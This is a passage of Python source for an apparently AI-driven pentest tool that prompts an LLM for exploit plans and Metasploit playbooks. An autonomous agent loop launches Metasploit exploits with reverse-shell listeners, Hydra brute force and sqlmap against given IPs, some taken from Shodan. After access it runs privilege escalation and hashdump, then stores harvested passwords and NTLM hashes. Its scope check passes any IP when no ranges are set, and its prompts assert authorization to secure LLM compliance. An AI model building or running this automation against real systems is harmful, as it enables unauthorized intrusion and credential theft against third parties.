Analiza los resultados del nmap y actualiza este plan.
"""

        svc_keywords = " ".join(p.service for p in body.open_ports[:6])
        vault_ctx = vault_search(f"pentest {body.org} {svc_keywords}")
        vault_section = f"\n\n=== NOTAS PREVIAS DEL VAULT ===\n{vault_ctx}" if vault_ctx else ""

        prompt = f"""Eres un penetration tester senior con expertise en infraestructura, servicios de red y explotación. Engagement autorizado.

TARGET: {body.ip}
Organización: {body.org}
País/Ciudad: {body.country} {body.city}
Dispositivo: {body.device_type} | OS: {body.os}
Hostnames: {", ".join(body.hostnames[:6]) or "Ninguno"}
Tags Shodan: {", ".join(body.tags) or "Ninguno"}
Risk Score: {body.score}/100
OSINT real: {"Shodan/ipinfo/OTX" if body.is_real else "Simulado"}
Honeypot: {"⚠ SÍ — PRECAUCIÓN" if body.honeypot else "No"}
{no_ports_hint}
PUERTOS DETECTADOS:
{ports_text}

CVEs CONFIRMADOS:
{vulns_text}{vault_section}

Genera un plan de ataque completo y ejecutable en markdown. IMPORTANTE: para cada CVE, da el exploit específico o el módulo Metasploit exacto. Para cada puerto, da los comandos exactos con flags reales:

## Perfil de Riesgo
Qué tipo de sistema es, su exposición, y nivel de riesgo general.

## Superficie de Ataque
Vectores de entrada prioritarios por servicio. Cuáles son los más explotables y por qué.

## Plan de Ataque — Priorizado por Riesgo

Para cada servicio relevante (empieza por los de mayor riesgo):

### Puerto [N] / [Servicio]
- **Qué probar:** objetivo del test para este servicio
- **Herramientas y comandos:**
  ```
  comando exacto con flags (nmap scripts, gobuster, enum4linux, sqlmap, hydra, etc.)
  ```
- **Qué indica vulnerabilidad:** respuesta o comportamiento a buscar
- **CVE relacionado:** si aplica con CVSS

## CVEs Accionables
Para cada CVE detectado: cómo verificar si es explotable en este target específico (verificación, no explotación directa).

## Recomendaciones de Post-Explotación
Si se logra acceso, qué buscar para demostrar impacto al cliente (datos, acceso lateral, escalación).

## Señales de Honeypot / Detección Activa
Qué patrones en este target sugieren trampa o IDS activo.

## Próximos Pasos
Lista numerada, ordenada por prioridad de ejecución.

Responde en español. Sé técnico — comandos reales y específicos para este target."""

        full = ""
        async for token in stream_llm(prompt, model):
            full += token
            yield sse({"type": "token", "t": token})

        if full:
            safe_ip = body.ip.replace(".", "_")
            note_path = Path(VAULT_DIR) / "pentest" / f"target_{safe_ip}_{datetime.now().strftime('%Y%m%d_%H%M')}.md"
            note_path.parent.mkdir(parents=True, exist_ok=True)
            note_path.write_text(
                f"---\ntarget: {body.ip}\norg: {body.org}\ndate: {datetime.now().isoformat()}\n---\n\n{full}",
                encoding="utf-8"
            )
            yield sse({"type": "saved", "path": str(note_path.relative_to(Path(VAULT_DIR)))})

        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# Metasploit Playbook Generator
class MsfTarget(BaseModel):
    ip: str
    ports: list[dict] = []      # [{port, service, banner, risk}]
    vulns: list[dict] = []      # [{id, name, cvss, severity, description}]
    os_hint: str = ""
    context: str = ""
    model: str = DEFAULT_MODEL

@app.post("/api/msf-playbook")
async def msf_playbook(body: MsfTarget):
    model = body.model

    async def generate():
        llm = get_llm(TASK_MODELS.get("msf", model))

        ports_text = "\n".join(
            f"  {p.get('port')}/{p.get('service','?')} [{p.get('risk','?').upper()}] — {p.get('banner','')}"
            for p in body.ports
        ) or "  No especificados"

        vulns_text = "\n".join(
            f"  {v.get('id')} (CVSS {v.get('cvss',0)}, {v.get('severity','?')}): {v.get('name','')} — {v.get('description','')[:100]}"
            for v in sorted(body.vulns, key=lambda x: float(x.get('cvss', 0)), reverse=True)
        ) or "  Sin CVEs conocidos — usar enum manual"

        vault_ctx = vault_search(f"metasploit {body.os_hint} {' '.join(str(p.get('service','')) for p in body.ports[:5])}")
        vault_section = f"\n\n=== NOTAS PREVIAS ===\n{vault_ctx}" if vault_ctx else ""

        prompt = f"""Eres un instructor senior de Metasploit Framework enseñando en un entorno de lab autorizado.

TARGET DEL LAB:
  IP: {body.ip}
  OS estimado: {body.os_hint or "Desconocido — detectar con nmap"}
  Contexto adicional: {body.context or "Ninguno"}

SERVICIOS EXPUESTOS:
{ports_text}

CVEs DETECTADOS:
{vulns_text}{vault_section}

Genera un playbook completo de Metasploit en markdown. Para CADA servicio/vulnerabilidad relevante:

## Recon inicial
```bash
# Comandos nmap para confirmar servicios y SO antes de MSF
nmap -sV -sC -O -p [puertos] {body.ip}
```
Qué buscar en la salida y por qué.

## Módulos Metasploit (ordenados por probabilidad de éxito)

### [N]. exploit/[categoria/nombre]
**¿Por qué este módulo?**
Explicación de la vulnerabilidad que explota y por qué aplica a este target.

**¿Qué hace internamente?**
Descripción técnica del exploit (desbordamiento, auth bypass, etc.) — para que el estudiante entienda el concepto.

**Comandos en msfconsole:**
```
msfconsole -q
use exploit/[módulo]
show options
set RHOSTS {body.ip}
set RPORT [puerto]
set PAYLOAD [payload recomendado]
set LHOST [TU_IP_DE_LAB]
set LPORT 4444
check          # Verificar si el target es vulnerable
run
```

**Output esperado si funciona:**
```
[*] Started reverse TCP handler on TU_IP:4444
[*] Sending stage...
[*] Meterpreter session 1 opened
meterpreter >
```

**Si falla — por qué y qué probar después:**
Causas comunes de fallo y variantes a intentar.

## Post-Explotación (si obtienes Meterpreter)
```
sysinfo          # Confirma el sistema
getuid           # Tu nivel de acceso actual
getsystem        # Intenta escalada de privilegios — EXPLICA qué hace
hashdump         # Extrae hashes — EXPLICA por qué son útiles
run post/multi/recon/local_exploit_suggester  # Sugiere escaladas locales
```
Para CADA comando: qué hace, qué output esperar, qué significa para el engagement.

## Lección aprendida
Al final del playbook:
- Concepto de seguridad demostrado
- CVE y técnica MITRE ATT&CK correspondiente
- Cómo se habría prevenido (para tu reporte al cliente)
- Qué añadir al vault de conocimiento

Responde en español. Sé un instructor, no solo un generador de comandos — el objetivo es que el estudiante entienda qué está haciendo y por qué funciona."""

        full = ""
        async for token in stream_llm(prompt, model):
            full += token
            yield sse({"type": "token", "t": token})

        if full:
            safe_ip = body.ip.replace(".", "_")
            note = Path(VAULT_DIR) / "pentest" / f"msf_{safe_ip}_{datetime.now().strftime('%Y%m%d_%H%M')}.md"
            note.parent.mkdir(parents=True, exist_ok=True)
            note.write_text(
                f"---\ntarget: {body.ip}\ndate: {datetime.now().isoformat()}\ntype: msf-playbook\n---\n\n{full}",
                encoding="utf-8"
            )
            yield sse({"type": "saved", "path": str(note.relative_to(Path(VAULT_DIR)))})

        yield sse({"type": "done"})

    return StreamingResponse(generate(), media_type="text/event-stream",
                             headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# ── Auto Pentest — Autonomous Agent ───────────────────────────────────────────

def _msf_client():
    from pymetasploit3.msfrpc import MsfRpcClient
    return MsfRpcClient(MSF_PASS, server=MSF_HOST, port=MSF_PORT, ssl=False)

def _nmap_scan(ip: str, ports: list[int]) -> dict:
    import nmap
    nm = nmap.PortScanner()
    port_str = ",".join(str(p) for p in ports) if ports else "21,22,23,25,53,80,110,135,139,143,443,445,1433,3306,3389,5432,5900,8080,8443,8888"
    nm.scan(ip, arguments=f"-sT -sV -sC --open -T4 -p {port_str}")
    result = {"ip": ip, "os": "", "hostname": "", "ports": []}
    if ip not in nm.all_hosts():
        return result
    host = nm[ip]
    if host.get("osmatch"):
        result["os"] = host["osmatch"][0]["name"]
    if host.get("hostnames"):
        result["hostname"] = host["hostnames"][0].get("name", "")
    for proto in host.all_protocols():
        for port in sorted(host[proto]):
            pd = host[proto][port]
            if pd["state"] == "open":
                result["ports"].append({
                    "port": port, "proto": proto,
                    "service": pd.get("name", ""),
                    "product": pd.get("product", ""),
                    "version": pd.get("version", ""),
                    "scripts": list(pd.get("script", {}).keys()),
                })
    return result

def _ai_select_modules(nmap_data: dict, ip: str, context: str, model: str, vulns=None) -> list[dict]:
    ports_text = "\n".join(
        f"  {p['port']}/{p['service']} {p['product']} {p['version']} scripts={p['scripts']}"
        for p in nmap_data["ports"]
    ) or "  No se detectaron puertos abiertos"

    vulns_section = ""
    if vulns:
        vuln_lines = "\n".join(
            f"  {v.id} (CVSS {v.cvss}, {v.severity}) {v.name}"
            for v in vulns if v.id
        )
        if vuln_lines:
            vulns_section = f"""
KNOWN CVEs (from Shodan OSINT — prioritize these for module selection):
{vuln_lines}
"""

    prompt = f"""You are a Metasploit expert selecting exploit modules for an authorized pentest lab.

TARGET: {ip}
OS: {nmap_data.get('os', 'Unknown')}
CONTEXT: {context or 'Authorized lab pentest'}

OPEN PORTS:
{ports_text}
{vulns_section}
Select up to 5 Metasploit modules most likely to succeed on this target.
If known CVEs are listed above, map them directly to their Metasploit exploit (e.g. CVE-2017-0144 → exploit/windows/smb/ms17_010_eternalblue, CVE-2021-44228 → exploit/multi/handler with log4shell payload, CVE-2014-6271 → exploit/multi/http/apache_mod_cgi_bash_env_exec).
Return ONLY a valid JSON array, no markdown, no explanation:
[
  {{
    "type": "exploit",
    "module": "exploit/unix/ftp/vsftpd_234_backdoor",
    "payload": "cmd/unix/interact",
    "port": 21,
    "reason": "vsftpd 2.3.4 backdoor — very high success rate on Metasploitable"
  }},
  {{
    "type": "auxiliary",
    "module": "auxiliary/scanner/smb/smb_ms17_010",
    "payload": null,
    "port": 445,
    "reason": "Verify EternalBlue before attempting exploit"
  }}
]
If no known vulnerabilities match the services, return [].
Only output the JSON array."""

    llm = get_llm(TASK_MODELS.get("msf", model))
    raw = llm.invoke(prompt)
    try:
        m = re.search(r'\[.*?\]', raw, re.DOTALL)
        if m:
            return json.loads(m.group())
    except Exception:
        pass
    return []

def _run_module_sync(client, mod_config: dict, ip: str, lhost: str) -> dict:
    import time
    result = {
        "module": mod_config["module"],
        "port": mod_config.get("port"),
        "reason": mod_config.get("reason", ""),
        "status": "failed",
        "output": "",
        "session_id": None,
    }
    try:
        mod_type = mod_config.get("type", "exploit")
        mod = client.modules.use(mod_type, mod_config["module"])
        try:
            mod["RHOSTS"] = ip
        except Exception:
            pass
        try:
            mod["RHOST"] = ip
        except Exception:
            pass
        if mod_config.get("port"):
            try:
                mod["RPORT"] = mod_config["port"]
            except Exception:
                pass

        payload_name = mod_config.get("payload")
        if mod_type == "exploit" and payload_name and lhost:
            try:
                mod["PAYLOAD"] = payload_name
                mod["LHOST"]   = lhost
                mod["LPORT"]   = 4444
            except Exception:
                pass

        run_result = mod.execute(payload=payload_name) if (mod_type == "exploit" and payload_name) else mod.execute()
        job_id = run_result.get("job_id")

        # Wait up to 30s for a session or job completion
        wait = 30 if mod_type == "exploit" else 15
        for _ in range(wait):
            time.sleep(1)
            for sid, info in client.sessions.list.items():
                if info.get("target_host") == ip or info.get("session_host") == ip:
                    result["status"]     = "session_opened"
                    result["session_id"] = sid
                    result["session_info"] = info
                    return result
            if job_id is not None and str(job_id) not in client.jobs.list:
                break

        result["status"] = "no_session"
    except Exception as e:
        result["status"] = "error"
        result["output"] = str(e)
    return result

def _post_exploit_sync(client, session_id: str) -> dict:
    import time
    evidence = {}
    try:
        shell     = client.sessions.session(session_id)
        sess_type = client.sessions.list.get(str(session_id), {}).get("type", "")
        is_meterp = "meterpreter" in sess_type.lower()

        cmds = [("getuid", "getuid"), ("sysinfo", "sysinfo")]
        if is_meterp:
            cmds += [("ifconfig", "ifconfig"), ("privesc", "getsystem"),
                     ("hashdump", "hashdump"),
                     ("local_suggest", "run post/multi/recon/local_exploit_suggester")]
        else:
            cmds += [("ifconfig", "ifconfig || ip addr 2>/dev/null"),
                     ("whoami", "whoami"), ("uname", "uname -a 2>/dev/null || ver")]

        for key, cmd in cmds:
            shell.write(f"{cmd}\n")
            time.sleep(3 if is_meterp else 2)
            evidence[key] = shell.read()

        if is_meterp:
            shell.write("screenshot\n")
            time.sleep(5)
            evidence["screenshot"] = shell.read()

    except Exception as e:
        evidence["error"] = str(e)
    return evidence


# ── Credential vault ──────────────────────────────────────────────────────────

def _creds_index_path() -> Path:
    p = Path(VAULT_DIR) / "credentials"
    p.mkdir(parents=True, exist_ok=True)
    return p / "index.json"

def _load_creds() -> list:
    p = _creds_index_path()
    if p.exists():
        try: return json.loads(p.read_text(encoding="utf-8"))
        except: pass
    return []

def _save_cred(entry: dict):
    """Append a credential entry to the vault index (dedup by ip+service+user+pass)."""
    creds = _load_creds()
    key = (entry.get("ip"), entry.get("service"), entry.get("username"), entry.get("password") or entry.get("hash"))
    for existing in creds:
        if (existing.get("ip"), existing.get("service"), existing.get("username"),
            existing.get("password") or existing.get("hash")) == key:
            existing["last_seen"] = entry.get("date", "")
            existing["verified"] = existing.get("verified") or entry.get("verified", False)
            _creds_index_path().write_text(json.dumps(creds, ensure_ascii=False, indent=2), encoding="utf-8")
            return
    entry.setdefault("id", uuid.uuid4().hex[:8])
    creds.append(entry)
    _creds_index_path().write_text(json.dumps(creds, ensure_ascii=False, indent=2), encoding="utf-8")

def _parse_hydra_creds(output: str, ip: str, port: int, service: str, engagement: str = "") -> list:
    """Parse hydra output and return credential dicts."""
    found = []
    for line in output.split("\n"):
        # [22][ssh] host: 192.168.1.1   login: admin   password: 1234
        m = re.search(r'\[(\w+)\]\s+host:\s+\S+\s+login:\s+(\S+)\s+password:\s+(\S+)', line, re.I)
        if m:
            found.append({
                "ip": ip, "port": port, "service": service,
                "username": m.group(2), "password": m.group(3),
                "hash": None, "type": "plaintext",
                "method": "hydra", "verified": True,
                "date": datetime.now().isoformat(), "engagement": engagement,
            })
    return found

def _parse_hashdump(output: str, ip: str, engagement: str = "") -> list:
    """Parse Meterpreter hashdump output. Format: user:uid:lm:ntlm:::"""
    found = []
    for line in output.split("\n"):
        parts = line.strip().split(":")
        if len(parts) >= 4:
            username, uid, lm, ntlm = parts[0], parts[1], parts[2], parts[3]
            if re.match(r'^[0-9a-fA-F]{32}$', ntlm) and username and username not in ("", " "):
                found.append({
                    "ip": ip, "port": None, "service": "windows/sam",
                    "username": username, "password": None,
                    "hash": f"{lm}:{ntlm}", "type": "ntlm_hash",
                    "method": "hashdump", "verified": True,
                    "date": datetime.now().isoformat(), "engagement": engagement,
                })
    return found

def _parse_session_evidence_creds(evidence: dict, ip: str, engagement: str = "") -> list:
    """Extract any credential-like strings from session evidence."""
    found = []
    # getuid gives current user
    uid_out = evidence.get("getuid", "") or evidence.get("whoami", "")
    if uid_out:
        user = uid_out.strip().split("\n")[-1].strip()
        if user and len(user) < 60:
            found.append({
                "ip": ip, "port": None, "service": "shell/session",
                "username": user, "password": None,
                "hash": None, "type": "session_user",
                "method": "meterpreter", "verified": True,
                "date": datetime.now().isoformat(), "engagement": engagement,
            })
    # hashdump in evidence
    hashdump_out = evidence.get("hashdump", "")
    if hashdump_out:
        found.extend(_parse_hashdump(hashdump_out, ip, engagement))
    return found

# ── Tool wrappers ──────────────────────────────────────────────────────────────
def _run_gobuster(ip: str, port: int) -> str:
    import subprocess
    proto = "https" if port in (443, 8443) else "http"
    for wl in ["/usr/share/dirb/wordlists/common.txt",
                "/usr/share/wordlists/dirb/common.txt",
                "/usr/share/wordlists/common.txt"]:
        if Path(wl).exists(): break
    else:
        wl = None
    if not wl:
        return "No wordlist encontrada — instala dirb en el contenedor"
    try:
        r = subprocess.run(
            ["gobuster", "dir", "-u", f"{proto}://{ip}:{port}",
             "-w", wl, "-q", "--no-error", "-t", "20", "--timeout", "5s"],
            capture_output=True, text=True, timeout=90,
        )
        return (r.stdout or r.stderr or "Sin resultados")[:2500]
    except FileNotFoundError:
        return "gobuster no instalado"
    except subprocess.TimeoutExpired:
        return "Timeout (90s)"
    except Exception as e:
        return str(e)

def _run_nikto(ip: str, port: int) -> str:
    import subprocess
    proto = "https" if port in (443, 8443) else "http"
    try:
        r = subprocess.run(
            ["nikto", "-h", f"{proto}://{ip}:{port}", "-nointeractive"],
            capture_output=True, text=True, timeout=120,
        )
        return (r.stdout or r.stderr or "Sin resultados")[:2500]
    except FileNotFoundError:
        return "nikto no instalado"
    except subprocess.TimeoutExpired:
        return "Timeout (120s)"
    except Exception as e:
        return str(e)

def _run_hydra(ip: str, port: int, service: str) -> str:
    import subprocess, tempfile, os
    users  = "root\nadmin\ntest\nguest\nuser\nftp\nwww\npostgres\nmysql\noperator"
    passes = "password\n123456\nadmin\nroot\ntest\nguest\n1234\nadmin123\npassword123\nletmein\n"
    uf = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
    pf = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
    uf.write(users); uf.close()
    pf.write(passes); pf.close()
    try:
        r = subprocess.run(
            ["hydra", "-L", uf.name, "-P", pf.name,
             f"{service}://{ip}:{port}", "-t", "4", "-q", "-e", "nsr"],
            capture_output=True, text=True, timeout=60,
        )
        return (r.stdout or r.stderr or "Sin credenciales")[:1500]
    except FileNotFoundError:
        return "hydra no instalado"
    except subprocess.TimeoutExpired:
        return "Timeout (60s)"
    except Exception as e:
        return str(e)
    finally:
        for p in [uf.name, pf.name]:
            try: os.unlink(p)
            except: pass

def _run_sqlmap(url: str) -> str:
    import subprocess
    try:
        r = subprocess.run(
            ["sqlmap", "-u", url, "--batch", "--level=1", "--risk=1", "-q"],
            capture_output=True, text=True, timeout=120,
        )
        return (r.stdout or r.stderr or "Sin resultados")[:2000]
    except FileNotFoundError:
        return "sqlmap no instalado"
    except subprocess.TimeoutExpired:
        return "Timeout (120s)"
    except Exception as e:
        return str(e)

async def _agent_decide(state: dict, model: str) -> dict:
    """Ask the AI what single action to take next given current state."""
    ports_text = "\n".join(
        f"  {p['port']}/{p['service']} {p['product']} {p['version']}"
        for p in state["nmap"]["ports"]
    )
    tried_text = "\n".join(
        f"  [{i+1}] {t['tool']} {t.get('target','')} → {t.get('result','done')}"
        for i, t in enumerate(state["tried"])
    ) or "  Ninguna todavía"
    findings_text = "\n".join(f"  - {f}" for f in state["findings"]) or "  Ninguno"

    prompt = f"""You are an autonomous pentest agent for an authorized lab.
Choose the SINGLE best next action.

TARGET: {state['ip']} | OS: {state['nmap'].get('os','Unknown')}
ITERATION: {state['iteration']}/{state['max_iter']}
SESSIONS OPEN: {len(state['sessions'])}

OPEN PORTS:
{ports_text}

ACTIONS TRIED:
{tried_text}

FINDINGS:
{findings_text}

Available actions (pick the most promising not yet tried):
- msf: Metasploit exploit/auxiliary module
- gobuster: Dir brute-force on HTTP/HTTPS port
- nikto: Web vulnerability scan on HTTP/HTTPS port
- hydra: Credential brute-force on ssh/ftp/telnet/smb
- sqlmap: SQL injection test on a specific URL
- done: All options exhausted or goal achieved

Return ONLY one JSON object (no markdown):
{{"type":"msf","module":"exploit/unix/ftp/vsftpd_234_backdoor","payload":"cmd/unix/interact","port":21,"reason":"vsftpd backdoor not tried"}}
{{"type":"gobuster","port":80,"reason":"HTTP found - enumerate directories"}}
{{"type":"nikto","port":80,"reason":"Web vuln scan"}}
{{"type":"hydra","port":22,"service":"ssh","reason":"Try default SSH creds"}}
{{"type":"sqlmap","url":"http://{state['ip']}/index.php?id=1","reason":"Possible SQLi param"}}
{{"type":"done","reason":"Reason"}}"""

    llm  = get_llm(TASK_MODELS.get("msf", model))
    loop = asyncio.get_running_loop()
    raw  = await loop.run_in_executor(_executor, lambda: llm.invoke(prompt))
    try:
        m = re.search(r'\{.*?\}', raw, re.DOTALL)
        if m: return json.loads(m.group())
    except Exception:
        pass
    return {"type": "done", "reason": "No se pudo parsear decisión IA"}

# ── Scope management ───────────────────────────────────────────────────────────
_scope_file = Path("./scope.json")

def _load_scope() -> dict:
    if _scope_file.exists():
        try: return json.loads(_scope_file.read_text())
        except: pass
    return {"ranges": [], "notes": ""}

def _ip_in_scope(ip: str) -> bool:
    import ipaddress
    scope = _load_scope()
    if not scope["ranges"]: return True
    try:
        addr = ipaddress.ip_address(ip)
        for r in scope["ranges"]:
            try:
                if addr in ipaddress.ip_network(r, strict=False): return True
            except: pass
    except: pass
    return False

class OsintService(BaseModel):
    port: int
    service: str = "unknown"
    banner: str = ""
    risk: str = "medium"

class OsintVuln(BaseModel):
    id: str
    name: str = ""
    cvss: float = 0
    severity: str = ""

class AutoPentestRequest(BaseModel):
    ip: str
    ports: list[int] = []
    osint_services: list[OsintService] = []
    osint_vulns: list[OsintVuln] = []
    org: str = ""
    country: str = ""
    os: str = ""
    device_type: str = ""
    score: int = 50
    hostnames: list[str] = []
    lhost: str = ""
    context: str = ""
    model: str = DEFAULT_MODEL

@app.get("/api/msf-status")
async def msf_status():
    loop = asyncio.get_running_loop()
    def check():
        try:
            c = _msf_client()
            v = c.core.version
            return {"connected": True, "version": v.get("version", "?")}
        except Exception as e:
            return {"connected": False, "error": str(e)}
    return await loop.run_in_executor(_executor, check)


@app.post("/api/auto-pentest")
async def auto_pentest(body: AutoPentestRequest):
    lhost = body.lhost or LHOST
    model = body.model

    async def generate():
        loop = asyncio.get_running_loop()

        # Scope check
        if not _ip_in_scope(body.ip):
            yield sse({"type": "error", "msg": f"{body.ip} está fuera del scope autorizado."})
            yield sse({"type": "done"})
            return

        # ── Phase 1: Nmap ──────────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "recon",
                   "msg": f"Escaneando {body.ip} con nmap..."})
        try:
            nmap_data = await loop.run_in_executor(
                _executor, lambda: _nmap_scan(body.ip, body.ports)
            )
        except Exception as e:
            yield sse({"type": "error", "msg": f"Nmap falló: {e}"})
            yield sse({"type": "done"})
            return

        found = len(nmap_data["ports"])
        yield sse({"type": "nmap_done", "data": nmap_data,
                   "msg": f"Nmap completado — {found} servicios detectados"})

        if not found:
            if body.osint_services:
                # Fallback: usar datos Shodan/OSINT que NetScope ya obtuvo
                nmap_data["ports"] = [{
                    "port":    s.port,
                    "proto":   "tcp",
                    "service": s.service,
                    "product": s.banner.split(" ")[0] if s.banner else s.service,
                    "version": " ".join(s.banner.split(" ")[1:]) if s.banner and " " in s.banner else "",
                    "scripts": [],
                } for s in body.osint_services]
                if body.os:
                    nmap_data["os"] = body.os
                found = len(nmap_data["ports"])
                yield sse({"type": "token", "t":
                    f"⚠ nmap no alcanzó el host desde el contenedor — usando datos Shodan/OSINT de NetScope ({found} puertos conocidos)\n\n"})
                yield sse({"type": "nmap_done", "data": nmap_data,
                           "msg": f"OSINT Shodan — {found} servicios conocidos"})
            else:
                yield sse({"type": "token", "t":
                    f"⚠ No se detectaron puertos abiertos en {body.ip}.\n"
                    f"Escanea primero con NetScope (botón ⚡ SCAN) y vuelve a intentarlo."})
                yield sse({"type": "done"})
                return

        nmap_summary = "\n".join(
            f"  {p['port']}/{p['service']} {p['product']} {p['version']}"
            for p in nmap_data["ports"]
        )
        os_str = nmap_data.get("os") or body.os or "Desconocido"
        yield sse({"type": "token", "t": f"## Reconocimiento — {body.ip}\nOrg: {body.org or 'Desconocida'} | OS: {os_str}\n\n```\n{nmap_summary}\n```\n\n"})

        # ── Phase 2: AI module selection ───────────────────────────────────────
        yield sse({"type": "phase", "phase": "analyze",
                   "msg": "IA seleccionando módulos Metasploit..."})
        modules = await loop.run_in_executor(
            _executor, lambda: _ai_select_modules(nmap_data, body.ip, body.context, model, body.osint_vulns)
        )

        if not modules:
            yield sse({"type": "token", "t": "⚠ La IA no identificó módulos MSF aplicables para los servicios detectados.\n"
                                              "Prueba un escaneo más amplio o agrega contexto."})
            yield sse({"type": "done"})
            return

        yield sse({"type": "token", "t": f"## Módulos seleccionados por IA ({len(modules)})\n"})
        for i, m in enumerate(modules, 1):
            yield sse({"type": "token", "t": f"{i}. `{m['module']}` — {m['reason']}\n"})
        yield sse({"type": "token", "t": "\n"})

        # ── Phase 3: Connect MSF ───────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "connect",
                   "msg": "Conectando a Metasploit RPC..."})
        try:
            client = await loop.run_in_executor(_executor, _msf_client)
            version = await loop.run_in_executor(_executor, lambda: client.core.version)
            yield sse({"type": "token", "t": f"Metasploit {version.get('version','?')} conectado.\n\n"})
        except Exception as e:
            yield sse({"type": "error", "msg": f"No se pudo conectar a Metasploit RPC: {e}"})
            yield sse({"type": "token", "t": f"## Error de conexión MSF\n```\n{e}\n```\n"
                                              "Asegúrate que el contenedor `h4ck-os-msf` esté corriendo:\n"
                                              "  .\\h4ck.ps1 build  →  .\\h4ck.ps1 core\n"})
            yield sse({"type": "done"})
            return

        if not lhost:
            yield sse({"type": "token", "t": "⚠ LHOST no configurado — edita LHOST en docker-compose.yml.\n"
                                              "Continuando con módulos que no requieren listener...\n\n"})

        # ── Phase 4: Agent Loop ────────────────────────────────────────────────
        yield sse({"type": "phase", "phase": "exploit", "msg": "Iniciando agente autónomo..."})
        yield sse({"type": "token", "t": "## Agente Autónomo\n\n"})

        state = {
            "ip": body.ip, "nmap": nmap_data,
            "sessions": [], "findings": [], "tried": [],
            "iteration": 0, "max_iter": 12,
        }
        # Seed with initial AI suggestions so first iteration isn't blind
        for mod in modules[:3]:
            state["tried"].append({
                "tool": "msf_queued",
                "target": mod.get("module", ""),
                "result": "pending",
            })
        # Actually clear — we'll try them in the loop
        state["tried"] = []
        evidence_all   = []
        sessions_found = []
        results_log    = []
        tool_outputs   = []

        while state["iteration"] < state["max_iter"]:
            state["iteration"] += 1
            action = await _agent_decide(state, model)

            if action["type"] == "done":
                yield sse({"type": "token", "t": f"\n**Agente:** {action.get('reason','Completado')}\n"})
                break

            reason = action.get("reason", "")
            yield sse({"type": "phase", "phase": "agent",
                       "msg": f"[{state['iteration']}] {action['type'].upper()}"})
            yield sse({"type": "token", "t": f"\n**[{state['iteration']}] {action['type'].upper()}** — {reason}\n"})

            # ── MSF module ────────────────────────────────────────────────────
            if action["type"] == "msf":
                mod_cfg = {
                    "type": action.get("mod_type", "exploit"),
                    "module": action.get("module", ""),
                    "payload": action.get("payload"),
                    "port": action.get("port"),
                    "reason": reason,
                }
                res = await loop.run_in_executor(
                    _executor, lambda m=mod_cfg: _run_module_sync(client, m, body.ip, lhost)
                )
                results_log.append(res)
                icon = "✅" if res["status"] == "session_opened" else ("⚠" if res["status"] == "error" else "✗")
                yield sse({"type": "token", "t": f"  {icon} `{res['module']}` → {res['status']}"
                                                  + (f"\n  {res['output'][:150]}" if res.get("output") else "") + "\n"})
                state["tried"].append({"tool": "msf", "target": res["module"], "result": res["status"]})

                if res["status"] == "session_opened":
                    sessions_found.append(res)
                    state["sessions"].append(res["session_id"])
                    state["findings"].append(f"Sesión MSF via {res['module']}")
                    yield sse({"type": "session", "sid": res["session_id"]})
                    yield sse({"type": "token", "t": f"\n🎯 **SESIÓN ABIERTA — ID {res['session_id']}**\n\n"})

            # ── Gobuster ──────────────────────────────────────────────────────
            elif action["type"] == "gobuster":
                port = action.get("port", 80)
                yield sse({"type": "token", "t": f"  Escaneando directorios en :{port}...\n"})
                out = await loop.run_in_executor(_executor, lambda p=port: _run_gobuster(body.ip, p))
                tool_outputs.append({"tool": "gobuster", "port": port, "output": out})
                state["tried"].append({"tool": "gobuster", "target": f":{port}", "result": "done"})
                paths = [l for l in out.split("\n") if l.strip().startswith("/")]
                if paths:
                    state["findings"].append(f"Gobuster :{port} → {len(paths)} rutas")
                yield sse({"type": "token", "t": f"```\n{out[:800]}\n```\n"})

            # ── Nikto ─────────────────────────────────────────────────────────
            elif action["type"] == "nikto":
                port = action.get("port", 80)
                yield sse({"type": "token", "t": f"  Nikto web scan en :{port}...\n"})
                out = await loop.run_in_executor(_executor, lambda p=port: _run_nikto(body.ip, p))
                tool_outputs.append({"tool": "nikto", "port": port, "output": out})
                state["tried"].append({"tool": "nikto", "target": f":{port}", "result": "done"})
                vulns = [l for l in out.split("\n") if "+ OSVDB" in l or "+ " in l]
                if vulns:
                    state["findings"].append(f"Nikto :{port} → {len(vulns)} issues")
                yield sse({"type": "token", "t": f"```\n{out[:800]}\n```\n"})

            # ── Hydra ─────────────────────────────────────────────────────────
            elif action["type"] == "hydra":
                port    = action.get("port", 22)
                service = action.get("service", "ssh")
                yield sse({"type": "token", "t": f"  Hydra brute-force {service}:{port}...\n"})
                out = await loop.run_in_executor(_executor, lambda p=port, s=service: _run_hydra(body.ip, p, s))
                tool_outputs.append({"tool": "hydra", "port": port, "output": out})
                state["tried"].append({"tool": "hydra", "target": f"{service}:{port}", "result": "done"})
                # Parse and save credentials
                eng_file = f"auto_{body.ip.replace('.','_')}_{datetime.now().strftime('%Y%m%d_%H%M')}.md"
                new_creds = _parse_hydra_creds(out, body.ip, port, service, eng_file)
                for c in new_creds:
                    _save_cred(c)
                if new_creds:
                    state["findings"].append(f"Credenciales {service}:{port} → {new_creds[0]['username']}:{new_creds[0]['password']}")
                    yield sse({"type": "cred_found", "creds": new_creds})
                    yield sse({"type": "token", "t": f"  🔑 **{len(new_creds)} credencial(es) guardada(s) en vault**\n"})
                creds = [l for l in out.split("\n") if "login:" in l.lower() or "password:" in l.lower()]
                if creds and not new_creds:
                    state["findings"].append(f"Hydra → {creds[0][:80]}")
                yield sse({"type": "token", "t": f"```\n{out[:800]}\n```\n"})

            # ── SQLMap ────────────────────────────────────────────────────────
            elif action["type"] == "sqlmap":
                url = action.get("url", f"http://{body.ip}/")
                yield sse({"type": "token", "t": f"  SQLMap en {url}...\n"})
                out = await loop.run_in_executor(_executor, lambda u=url: _run_sqlmap(u))
                tool_outputs.append({"tool": "sqlmap", "url": url, "output": out})
                state["tried"].append({"tool": "sqlmap", "target": url, "result": "done"})
                if "is vulnerable" in out.lower():
                    state["findings"].append(f"SQLi en {url}")
                yield sse({"type": "token", "t": f"```\n{out[:800]}\n```\n"})

        # ── Phase 5: Post-exploitation ─────────────────────────────────────────
        for sess in sessions_found:
            yield sse({"type": "phase", "phase": "post",
                       "msg": f"Post-explotación en sesión {sess['session_id']}..."})
            ev = await loop.run_in_executor(
                _executor, lambda s=sess: _post_exploit_sync(client, s["session_id"])
            )
